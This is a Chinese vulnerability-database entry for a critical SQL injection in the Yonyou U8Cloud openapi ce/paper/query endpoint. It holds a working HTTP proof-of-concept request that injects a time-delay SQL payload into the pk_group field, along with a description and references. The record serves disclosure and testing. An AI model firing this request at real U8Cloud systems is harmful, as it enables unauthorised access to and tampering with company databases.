---
title: 用友U8Cloud /u8cloud/openapi/ce.paper.query SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 用友
product: 用友U8Cloud
published: '2025-12-12'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/0J-AyP_LlBmrRtv61T5XuvCnwYnRTwXv9i-P75V6eDHfRFiXjv-cKemyHZNfbxTSlsbzjDJrmyfHm3mAMzsiM25Oaac_qzTPAbzhvftDZmiN3ltVhw
references:
- https://mrxn.net/jswz/u8cloud-openapi-ce-paper-query-sqli.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
---

# 用友U8Cloud /u8cloud/openapi/ce.paper.query SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0J-AyP_LlBmrRtv61T5XuvCnwYnRTwXv9i-P75V6eDHfRFiXjv-cKemyHZNfbxTSlsbzjDJrmyfHm3mAMzsiM25Oaac_qzTPAbzhvftDZmiN3ltVhw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：用友U8Cloud
- **收录日期**：2025-12-12
- **PoC 状态**：Public

## 描述

用友U8Cloud是一款企业管理软件，广泛应用于财务、供应链、生产制造等领域。该漏洞存在于接口{{{backquote}}}/u8cloud/openapi/ce.paper.query{{{backquote}}}中，攻击者可以通过构造恶意的SQL语句，利用该漏洞获取数据库中的敏感信息，甚至可能对数据库进行修改或删除操作。

## PoC

```http
POST /u8cloud/openapi/ce/paper/query?appcode=lbsj&isEncrypt=N HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 94
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate, br
Accept: */*
Connection: keep-alive
Accept-Language: en-US;q=0.9,en;q=0.8
Cache-Control: max-age=0

{
  "paperexecute": [
    { "pk_group": "1'; WAITFOR DELAY '0:0:5'--", "pk_paper": "1" }
  ]
}
```

独立文件：[`pocs/2025/2025_用友u8cloud-u8cloud-openapi-ce-paper-query-sql-注入漏洞.http`](../../pocs/2025/2025_用友u8cloud-u8cloud-openapi-ce-paper-query-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou
- https://mrxn.net/jswz/u8cloud-openapi-ce-paper-query-sqli.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
